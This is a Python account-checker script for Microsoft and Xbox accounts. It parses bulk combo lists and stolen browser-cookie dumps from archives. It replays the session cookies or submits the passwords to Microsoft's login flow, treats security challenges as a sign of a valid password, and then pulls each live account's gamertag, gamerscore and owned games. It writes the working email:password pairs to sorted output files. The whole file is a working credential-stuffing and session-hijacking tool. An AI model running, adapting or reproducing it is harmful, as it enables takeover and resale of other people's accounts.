#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nucleus: parse account files -> validate on Microsoft -> pull Xbox profile + games.
Only talks to Microsoft's own endpoints.
"""

import csv
import json
import os
import re
import shutil
import subprocess
import tempfile
import threading
import time
import zipfile

import requests

try:
    requests.packages.urllib3.disable_warnings()
except Exception:
    pass

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0")

MSA_OAUTH = "https://login.live.com/oauth20_authorize.srf"
MSA_REDIRECT = "https://login.live.com/oauth20_desktop.srf"
CLIENT_XBOX = "0000000048093EE3"
SCOPE_XBOX = "service::user.auth.xboxlive.com::MBI_SSL"

COOKIE_BASES = ("live.com", "microsoft.com", "xbox.com", "xboxlive.com",
                "msn.com", "office.com", "outlook.com", "hotmail.com",
                "microsoftonline.com", "bing.com", "skype.com", "sharepoint.com",
                "windows.com", "azure.com", "msauth.net", "xboxab.com",
                "playfabapi.com", "xboxservices.com", "xbox.co",
                "minecraft.net", "mojang.com")

EMAIL_RE = re.compile(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}")

_print_lock = threading.Lock()


def log(*a):
    with _print_lock:
        print(*a, flush=True)


# ---------------------------------------------------------------- parsing


def _clean_email(v):
    if not v:
        return ""
    v = str(v).strip().strip("<>[]() ").replace("%40", "@").replace("&#64;", "@")
    m = EMAIL_RE.search(v)
    return m.group(0) if m else v


def _num(v):
    try:
        return float(v)
    except Exception:
        return 0.0


def _parse_cookies(raw):
    """Cookie-Editor JSON array, or Netscape cookies.txt."""
    cookies = []
    i = raw.find("[")
    while i != -1 and not cookies:
        depth, j, in_str, esc = 0, i, False, False
        while j < len(raw):
            ch = raw[j]
            if in_str:
                if esc:
                    esc = False
                elif ch == "\\":
                    esc = True
                elif ch == '"':
                    in_str = False
            else:
                if ch == '"':
                    in_str = True
                elif ch == "[":
                    depth += 1
                elif ch == "]":
                    depth -= 1
                    if depth == 0:
                        j += 1
                        break
            j += 1
        chunk = raw[i:j]
        if '"name"' in chunk and '"value"' in chunk:
            try:
                arr = json.loads(chunk)
                if isinstance(arr, list):
                    cookies = [c for c in arr
                               if isinstance(c, dict) and c.get("name")]
            except Exception:
                cookies = []
        i = raw.find("[", j)

    if not cookies:
        for line in raw.splitlines():
            line = line.rstrip("\r")
            if not line.strip() or line.startswith("#"):
                continue
            parts = line.split("\t")
            if len(parts) < 7:
                continue
            dom, _flag, pth, _sec, exp, name, val = parts[:7]
            if not name or "." not in dom:
                continue
            cookies.append({"domain": dom, "path": pth or "/", "name": name,
                            "value": val, "expirationDate": _num(exp)})
    return cookies


def _field(raw, name):
    m = re.search(r"^\s*" + re.escape(name) + r"\s*[:=]\s*(.*)$", raw,
                  re.M | re.I)
    if not m:
        return ""
    val = m.group(1).strip()
    return "" if val.lower() in ("n/a", "none", "-", "unknown") else val


def _parse_games_block(raw):
    """'Games G-Score :' followed by '- Title: 135' lines."""
    games, started = [], False
    for line in raw.splitlines():
        if re.match(r"^\s*Games\b", line, re.I) and ":" in line:
            started = True
            continue
        if not started:
            continue
        if re.match(r"^\s*(Captured|Type|Subscriptions|Country|Inbox|Capes|"
                    r"MC Name|UUID|Email|Gamertag|Gamerscore|Tier)\b", line, re.I):
            break
        if line.strip().startswith("─"):
            break
        m = re.match(r"^\s*[-•*]\s*(.+?)\s*(?:\(([^)]*)\))?\s*(?::\s*(\d+))?\s*$",
                     line)
        if m and m.group(1):
            games.append({"name": m.group(1).strip(),
                          "platform": (m.group(2) or "").strip(),
                          "score": int(m.group(3) or 0),
                          "source": "file"})
    return games


def parse_account_file(path):
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        raw = f.read()

    email = _clean_email(_field(raw, "Email"))
    password = _field(raw, "Password")
    cookies = _parse_cookies(raw)

    if not cookies and not email:
        line = raw.strip()
        m = re.match(r"^([^\s:;|]+@[^\s:;|]+)[:;|]([^\s]+)$", line)
        if m:
            email, password = _clean_email(m.group(1)), m.group(2)

    if not email:
        for c in cookies:
            n = str(c.get("name", "")).lower()
            if n in ("mspauth", "msppre", "mspana", "mspprof"):
                hit = EMAIL_RE.search(str(c.get("value", "")).replace("%40", "@"))
                if hit:
                    email = hit.group(0)
                    break

    if not email:
        base = re.sub(r"\.(txt|csv|json)$", "", os.path.basename(path), flags=re.I)
        base = base.strip("[]（）() ")
        if "@" in base:
            email = _clean_email(base)

    return {"file": os.path.basename(path), "email": email, "password": password,
            "gamertag_file": _field(raw, "Gamertag"),
            "tier": _field(raw, "Tier"),
            "subs": _field(raw, "Subscriptions") or _field(raw, "Type"),
            "country": _field(raw, "Country"),
            "file_games": _parse_games_block(raw), "cookies": cookies}


# ---------------------------------------------------------------- collect


def _extract_archive(path, dst):
    low = path.lower()
    if low.endswith(".zip"):
        with zipfile.ZipFile(path) as z:
            for n in z.namelist():
                if n.endswith("/"):
                    continue
                safe = os.path.normpath(n).lstrip("\\/")
                if safe.startswith(".."):
                    continue
                out = os.path.join(dst, safe)
                os.makedirs(os.path.dirname(out), exist_ok=True)
                with z.open(n) as src, open(out, "wb") as f:
                    shutil.copyfileobj(src, f)
        return True

    # pure-python fallbacks (work even when no unrar/7z binary is installed)
    try:
        if low.endswith(".7z"):
            import py7zr
            with py7zr.SevenZipFile(path) as z:
                z.extractall(path=dst)
            return True
        if low.endswith(".rar"):
            import rarfile
            for tool in ("unrar", "unar", "bsdtar", "7z", "7za"):
                if shutil.which(tool):
                    rarfile.UNRAR_TOOL = tool
                    break
            with rarfile.RarFile(path) as z:
                z.extractall(dst)
            return True
    except Exception:
        pass

    cands = [["unrar", "x", "-o+", "-idq", path, dst + os.sep],
             ["bsdtar", "-xf", path, "-C", dst],
             ["unrar-free", "-x", path, dst + os.sep],
             ["7z", "x", "-y", "-o" + dst, path],
             ["7za", "x", "-y", "-o" + dst, path],
             [r"C:\Program Files\WinRAR\UnRAR.exe", "x", "-o+", "-y",
              path, dst + os.sep],
             [r"C:\Program Files (x86)\WinRAR\UnRAR.exe", "x", "-o+", "-y",
              path, dst + os.sep],
             [r"C:\Program Files\7-Zip\7z.exe", "x", "-y", "-o" + dst, path]]
    for c in cands:
        if not (shutil.which(c[0]) or os.path.exists(c[0])):
            continue
        try:
            subprocess.run(c, capture_output=True, timeout=1800)
            return True
        except Exception:
            pass
    return False


def collect_accounts(inp, max_accounts=20000):
    tmp = None
    root = inp
    if os.path.isfile(inp) and inp.lower().endswith((".zip", ".rar", ".7z")):
        tmp = tempfile.mkdtemp(prefix="xbx_")
        if not _extract_archive(inp, tmp):
            shutil.rmtree(tmp, ignore_errors=True)
            raise RuntimeError("ARCHIVE_FAIL")
        root = tmp

    files = []
    if os.path.isdir(root):
        for dp, _dn, fn in os.walk(root):
            for n in fn:
                if n.lower().endswith((".txt", ".csv", ".json", ".log")):
                    files.append(os.path.join(dp, n))
    else:
        files.append(root)
    files.sort()

    accounts = []
    for p in files:
        try:
            if os.path.getsize(p) == 0:
                continue
        except OSError:
            continue
        try:
            acc = parse_account_file(p)
        except Exception:
            continue

        if not acc["cookies"]:
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                lines = [l.strip() for l in f if l.strip()]
            pairs = []
            for line in lines:
                m = re.match(r"^([^\s:;|]+@[^\s:;|]+)[:;|]([^\s]+)$", line)
                if m:
                    pairs.append((_clean_email(m.group(1)), m.group(2)))
            if len(pairs) >= 2:
                for em, pw in pairs:
                    accounts.append({"file": os.path.basename(p), "email": em,
                                     "password": pw, "gamertag_file": "",
                                     "tier": "", "subs": "", "country": "",
                                     "file_games": [], "cookies": []})
                    if len(accounts) >= max_accounts:
                        break
                continue

        accounts.append(acc)
        if len(accounts) >= max_accounts:
            break

    if tmp:
        shutil.rmtree(tmp, ignore_errors=True)

    seen, out = set(), []
    for a in accounts:
        if not a["email"] and not a["cookies"]:
            continue
        key = (a["email"].lower(), len(a["cookies"]))
        if key in seen:
            continue
        seen.add(key)
        out.append(a)
    return out


# ---------------------------------------------------------------- auth


def build_session(cookies):
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"})
    now = time.time()
    for c in cookies:
        dom = str(c.get("domain") or "").lstrip(".").lower()
        if not dom or not any(dom == b or dom.endswith("." + b)
                              for b in COOKIE_BASES):
            continue
        exp = _num(c.get("expirationDate"))
        if exp and exp < now:
            continue
        try:
            s.cookies.set(str(c.get("name")), str(c.get("value") or ""),
                          domain=dom, path=c.get("path") or "/")
        except Exception:
            pass
    return s


def silent_token(session, client_id=CLIENT_XBOX, scope=SCOPE_XBOX):
    url = MSA_OAUTH
    params = {"client_id": client_id, "scope": scope, "response_type": "token",
              "redirect_uri": MSA_REDIRECT, "prompt": "none"}
    for _ in range(7):
        r = session.get(url, params=params, allow_redirects=False, timeout=30)
        loc = r.headers.get("Location", "")
        if "access_token=" in loc:
            m = re.search(r"access_token=([^&#]+)", loc)
            return (requests.utils.unquote(m.group(1)), "ok") if m else (None, "token_parse")
        if not loc:
            return None, "no_redirect_%s" % r.status_code
        if "error=" in loc:
            m = re.search(r"error=([^&]+)", loc)
            return None, (m.group(1) if m else "error").replace("+", "_")
        url, params = loc, None
    return None, "redirect_loop"


def password_login(email, password, session=None):
    """Best effort web login -> (msa_token, reason). 'challenge' = pass likely ok."""
    s = session or requests.Session()
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"})
    try:
        r = s.get(MSA_OAUTH, params={
            "client_id": CLIENT_XBOX, "scope": SCOPE_XBOX,
            "response_type": "token", "redirect_uri": MSA_REDIRECT,
            "prompt": "login"}, timeout=30)
        html = r.text or ""
        m = re.search(r'name="PPFT"[^>]*value="([^"]+)"', html)
        act = re.search(r'id="i0281"[^>]*action="([^"]+)"', html) or \
            re.search(r'<form[^>]+action="(https://login\.live\.com/[^"]+)"', html)
        if not m or not act:
            return None, "flow_blocked"
        data = {"login": email, "passwd": password, "PPFT": m.group(1),
                "type": "11", "LoginOptions": "3", "i13": "0",
                "CookieDisclosure": "0", "IsFidoSupported": "0",
                "isSignupPost": "0", "isRecoveryAttemptPost": "0",
                "PPSX": "Passp", "NewUser": "1", "FoundMSAs": "",
                "fspost": "0", "i21": "0", "wp": "0", "tw": "0",
                "wreply": MSA_REDIRECT}
        r2 = s.post(act.group(1).replace("&amp;", "&"), data=data,
                    allow_redirects=False, timeout=30)
        loc = r2.headers.get("Location", "")
        body = r2.text or ""
        hops = 0
        while loc and hops < 8:
            hops += 1
            if "access_token=" in loc:
                t = re.search(r"access_token=([^&#]+)", loc)
                return (requests.utils.unquote(t.group(1)), "ok") if t else (None, "token_parse")
            if re.search(r"(?i)(error=|coverseg|proof|PPSA|identity/confirm|Abuse|interrupt)", loc):
                return None, "challenge"
            r3 = s.get(loc, allow_redirects=False, timeout=30)
            body = r3.text or ""
            loc = r3.headers.get("Location", "")
            if re.search(r"(?i)Help us (protect|secure)|Verify your identity|"
                         r"code we sent|Enter the characters", body):
                return None, "challenge"
        if re.search(r"(?i)Help us (protect|secure)|Verify your identity|"
                     r"Enter the characters|code we sent", body):
            return None, "challenge"
        if re.search(r"(?i)password is incorrect|account or password is incorrect|"
                     r"isn.t correct", body):
            return None, "bad_password"
        return None, "no_token"
    except Exception as e:
        return None, "ERR:" + type(e).__name__


# ---------------------------------------------------------------- xbox api


def xbl_user_auth(msa_token):
    r = requests.post("https://user.auth.xboxlive.com/user/authenticate",
                      json={"RpsTicket": "d=" + msa_token,
                            "SiteName": "user.auth.xboxlive.com",
                            "RelyingParty": "http://auth.xboxlive.com",
                            "UseModernGamertag": True},
                      headers={"x-xbl-contract-version": "1",
                               "Content-Type": "application/json",
                               "Accept": "application/json", "User-Agent": UA},
                      timeout=30)
    if r.status_code != 200:
        return None, None, "xbl_%s" % r.status_code
    j = r.json()
    tok = j.get("Token")
    uhs = ((j.get("DisplayClaims") or {}).get("xui") or [{}])[0].get("uhs")
    if not tok or not uhs:
        return None, None, "xbl_parse"
    return tok, uhs, "ok"


def xsts_auth(xbl_token, relying_party="http://xboxlive.com"):
    r = requests.post("https://xsts.auth.xboxlive.com/xsts/authorize",
                      json={"RelyingParty": relying_party, "Token": xbl_token,
                            "Properties": {"UserTokens": [xbl_token],
                                           "SandboxId": "RETAIL"}},
                      headers={"x-xbl-contract-version": "1",
                               "Content-Type": "application/json",
                               "Accept": "application/json", "User-Agent": UA},
                      timeout=30)
    if r.status_code != 200:
        try:
            err = str(r.json().get("XErr") or r.status_code)
        except Exception:
            err = "xsts_%s" % r.status_code
        return None, None, None, err
    j = r.json()
    xui = ((j.get("DisplayClaims") or {}).get("xui") or [{}])[0]
    return j.get("Token"), xui.get("uhs"), xui.get("xid"), "ok"


def xbox_profile(uhs, xsts):
    r = requests.get("https://profile.xboxlive.com/users/me/profile/settings",
                     params={"settings": "Gamertag,Gamerscore,"
                                         "UniqueModernGamertag"},
                     headers={"x-xbl-contract-version": "2",
                              "Accept": "application/json", "User-Agent": UA,
                              "Authorization": "XBL3.0 x=%s;%s" % (uhs, xsts)},
                     timeout=30)
    if r.status_code != 200:
        return {}
    try:
        st = ((r.json().get("profileUsers") or [{}])[0].get("settings") or [])
        return {d.get("id"): d.get("value") for d in st if isinstance(d, dict)}
    except Exception:
        return {}


def owned_games(uhs, xsts, xuid, market="US", lang="en-US"):
    items = []
    if not xuid:
        return items
    headers = {"Authorization": "XBL3.0 x=%s;%s" % (uhs, xsts),
               "Content-Type": "application/json",
               "Accept": "application/json", "User-Agent": UA,
               "x-xbl-contract-version": "1", "MS-CV": "0.0"}
    body = {"beneficiaries": [{"identityType": "XboxLive",
                               "identityValue": str(xuid)}],
            "entitlementFilters": ["Games"], "market": market,
            "languages": [lang], "maxPageSize": 100,
            "includeSatisfiedEntitlements": True,
            "deviceFamily": "Windows.Xbox"}
    cont = None
    for _ in range(10):
        if cont:
            body["continuationToken"] = cont
        try:
            r = requests.post("https://collections.mp.microsoft.com/v6.0/"
                              "collections/query", json=body, headers=headers,
                              timeout=40)
        except Exception:
            break
        if r.status_code != 200:
            break
        try:
            j = r.json()
        except Exception:
            break
        for it in (j.get("items") or []):
            items.append({"productId": it.get("productId") or it.get("ProductId"),
                          "name": it.get("name") or it.get("ProductTitle") or "",
                          "kind": it.get("productKind") or "",
                          "source": "owned"})
        cont = j.get("continuationToken")
        if not cont:
            break
    return items


def resolve_product_names(products, market="US", lang="en-US"):
    ids = [p["productId"] for p in products
           if p.get("productId") and not p.get("name")]
    ids = list(dict.fromkeys(ids))
    out = {}
    for i in range(0, len(ids), 40):
        chunk = ids[i:i + 40]
        try:
            r = requests.get("https://displaycatalog.mp.microsoft.com/v7.0/products",
                             params={"bigIds": ",".join(chunk), "market": market,
                                     "languages": lang, "MS-CV": "0.0"},
                             headers={"User-Agent": UA}, timeout=40)
            if r.status_code != 200:
                continue
            for prod in (r.json().get("Products") or []):
                loc = (prod.get("LocalizedProperties") or [{}])[0]
                title = loc.get("ProductTitle")
                if prod.get("ProductId") and title:
                    out[prod["ProductId"]] = title
        except Exception:
            continue
    return out


def title_history(uhs, xsts, xuid):
    if not xuid:
        return []
    try:
        r = requests.get("https://titlehub.xboxlive.com/users/xuid(%s)/titles/"
                         "titlehistory/decoration/detail" % xuid,
                         params={"maxItems": 1000},
                         headers={"x-xbl-contract-version": "2",
                                  "Accept": "application/json", "User-Agent": UA,
                                  "Authorization": "XBL3.0 x=%s;%s" % (uhs, xsts)},
                         timeout=40)
        if r.status_code != 200:
            return []
        out = []
        for t in (r.json().get("titles") or []):
            ach = t.get("achievement") or {}
            if t.get("name"):
                out.append({"name": t["name"],
                            "score": ach.get("currentGamerscore") or 0,
                            "source": "played"})
        return out
    except Exception:
        return []


# ---------------------------------------------------------------- check


def check_account(acc, want_games=True, market="US", lang="en-US"):
    res = {"email": acc["email"], "password": acc["password"],
           "gamertag": acc["gamertag_file"], "gamerscore": "",
           "tier": acc["tier"], "subs": acc["subs"], "country": acc["country"],
           "status": "DEAD", "reason": "", "games": list(acc["file_games"]),
           "games_count": len(acc["file_games"]), "cookies": len(acc["cookies"]),
           "file": acc["file"]}

    token, why = None, ""
    if acc["cookies"]:
        session = build_session(acc["cookies"])
        if not len(session.cookies):
            res["reason"] = "cookies_expired"
            return res
        token, why = silent_token(session)
        if not token:
            res["reason"] = "msa_" + why
            return res
    elif acc["password"]:
        token, why = password_login(acc["email"], acc["password"])
        if not token:
            res["status"] = "CHECK" if why == "challenge" else "DEAD"
            res["reason"] = "login_" + why
            return res
    else:
        res["reason"] = "no_cookies_no_password"
        return res

    res["reason"] = "msa_ok"

    xbl, uhs, err = xbl_user_auth(token)
    if not xbl:
        res["status"] = "WORKING_MS"
        res["reason"] = err
        return res

    xsts, uhs2, xuid, err = xsts_auth(xbl, "http://xboxlive.com")
    if not xsts:
        res["status"] = "WORKING_MS"
        res["reason"] = "xsts_" + (err or "")
        return res
    uhs = uhs2 or uhs

    res["status"] = "WORKING"
    prof = xbox_profile(uhs, xsts)
    res["gamertag"] = prof.get("Gamertag") or prof.get("UniqueModernGamertag") or res["gamertag"]
    if prof.get("Gamerscore"):
        res["gamerscore"] = str(prof["Gamerscore"])

    if not want_games:
        return res

    got = []
    try:
        cxsts, _u, _x, _e = xsts_auth(xbl, "http://collections.mp.microsoft.com")
        if cxsts:
            got = owned_games(uhs, cxsts, xuid, market, lang)
            if any(not g.get("name") for g in got):
                names = resolve_product_names(got, market, lang)
                for g in got:
                    if not g.get("name") and g.get("productId"):
                        g["name"] = names.get(g["productId"], "")
    except Exception:
        pass

    played = title_history(uhs, xsts, xuid)
    index = {g["name"].strip().lower(): g for g in res["games"] if g.get("name")}
    for g in got + played:
        name = (g.get("name") or "").strip()
        if not name:
            continue
        k = name.lower()
        if k in index:
            if g.get("score"):
                index[k]["score"] = max(int(index[k].get("score") or 0),
                                        int(g.get("score") or 0))
            continue
        entry = {"name": name, "score": int(g.get("score") or 0),
                 "source": g.get("source", "")}
        index[k] = entry
        res["games"].append(entry)

    res["games"].sort(key=lambda g: (-int(g.get("score") or 0), g["name"].lower()))
    res["games_count"] = len(res["games"])
    return res


def run_all(accounts, workers=8, want_games=True, market="US", lang="en-US",
            progress=None, stop=None):
    from concurrent.futures import ThreadPoolExecutor, as_completed
    results, done, total = [], 0, len(accounts)
    with ThreadPoolExecutor(max_workers=max(1, workers)) as ex:
        futs = {ex.submit(check_account, a, want_games, market, lang): a
                for a in accounts}
        for f in as_completed(futs):
            if stop is not None and stop.is_set():
                break
            try:
                r = f.result()
            except Exception as e:
                a = futs[f]
                r = {"email": a["email"], "password": a["password"],
                     "gamertag": a["gamertag_file"], "gamerscore": "",
                     "tier": a["tier"], "subs": a["subs"], "country": a["country"],
                     "status": "DEAD", "reason": "ERR:" + type(e).__name__,
                     "games": a["file_games"], "games_count": len(a["file_games"]),
                     "cookies": len(a["cookies"]), "file": a["file"]}
            results.append(r)
            done += 1
            if progress:
                try:
                    progress(done, total, r)
                except Exception:
                    pass
    results.sort(key=lambda r: (0 if r["status"] == "WORKING" else 1,
                                -int(r.get("games_count") or 0),
                                (r.get("email") or "").lower()))
    return results


# ---------------------------------------------------------------- reports


def _fmt_games(games, limit=None):
    rows = games[:limit] if limit else games
    lines = []
    for g in rows:
        sc = " (%d G)" % g["score"] if g.get("score") else ""
        lines.append("   - %s%s" % (g["name"], sc))
    if limit and len(games) > limit:
        lines.append("   ... +%d لعبة" % (len(games) - limit))
    return "\n".join(lines)


def build_reports(results, outdir):
    os.makedirs(outdir, exist_ok=True)
    working = [r for r in results if r["status"] == "WORKING"]
    ms_only = [r for r in results if r["status"] == "WORKING_MS"]
    check = [r for r in results if r["status"] == "CHECK"]
    dead = [r for r in results if r["status"] == "DEAD"]

    csv_path = os.path.join(outdir, "accounts_games.csv")
    with open(csv_path, "w", newline="", encoding="utf-8-sig") as f:
        w = csv.writer(f)
        w.writerow(["email", "password", "status", "gamertag", "gamerscore",
                    "games_count", "tier", "subscriptions", "country",
                    "games", "reason"])
        for r in results:
            w.writerow([r["email"], r["password"], r["status"], r["gamertag"],
                        r["gamerscore"], r["games_count"], r["tier"], r["subs"],
                        r["country"], " | ".join(g["name"] for g in r["games"]),
                        r["reason"]])

    p_work = os.path.join(outdir, "Working_With_Games.txt")
    with open(p_work, "w", encoding="utf-8") as f:
        f.write("=== الحسابات الشغالة مع ألعابها (%d) ===\n\n" % len(working))
        for i, r in enumerate(working, 1):
            head = r["email"] + ((" : " + r["password"]) if r["password"] else "")
            f.write("%d) %s\n" % (i, head))
            f.write("   Gamertag: %s   Gamerscore: %s\n"
                    % (r["gamertag"] or "-", r["gamerscore"] or "-"))
            if r["subs"]:
                f.write("   Subs: %s\n" % r["subs"])
            f.write("   Games (%d):\n%s\n\n"
                    % (r["games_count"], _fmt_games(r["games"]) or "   -"))

    p_emails = os.path.join(outdir, "Working_Emails.txt")
    with open(p_emails, "w", encoding="utf-8") as f:
        for r in working:
            f.write("%s%s\n" % (r["email"],
                                (":" + r["password"]) if r["password"] else ""))

    p_dead = os.path.join(outdir, "Dead_Accounts.txt")
    with open(p_dead, "w", encoding="utf-8") as f:
        for r in dead:
            f.write("%s%s  # %s\n" % (r["email"],
                                      (":" + r["password"]) if r["password"] else "",
                                      r["reason"]))

    p_check = os.path.join(outdir, "Need_Manual_Check.txt")
    with open(p_check, "w", encoding="utf-8") as f:
        for r in check:
            f.write("%s%s  # %s\n" % (r["email"],
                                      (":" + r["password"]) if r["password"] else "",
                                      r["reason"]))

    p_full = os.path.join(outdir, "FULL_REPORT.txt")
    with open(p_full, "w", encoding="utf-8") as f:
        f.write("Total: %d | Working: %d | MS-only: %d | Check: %d | Dead: %d\n\n"
                % (len(results), len(working), len(ms_only), len(check), len(dead)))
        for r in results:
            f.write("[%s] %s%s\n" % (r["status"], r["email"],
                                     ((" : " + r["password"]) if r["password"] else "")))
            if r["status"] in ("WORKING", "WORKING_MS"):
                f.write("     GT:%s GS:%s GAMES:%d %s\n"
                        % (r["gamertag"] or "-", r["gamerscore"] or "-",
                           r["games_count"], r["reason"]))
            else:
                f.write("     %s\n" % r["reason"])

    return {"csv": csv_path, "working_txt": p_work, "emails": p_emails,
            "dead": p_dead, "check": p_check, "full": p_full,
            "counts": {"total": len(results), "working": len(working),
                       "ms_only": len(ms_only), "check": len(check),
                       "dead": len(dead),
                       "games": sum(r["games_count"] for r in working)}}


def zip_reports(paths, outdir, name="Xbox_Accounts_With_Games.zip"):
    out = os.path.join(outdir, name)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for p in paths.values():
            if isinstance(p, str) and os.path.exists(p):
                z.write(p, os.path.basename(p))
    return out
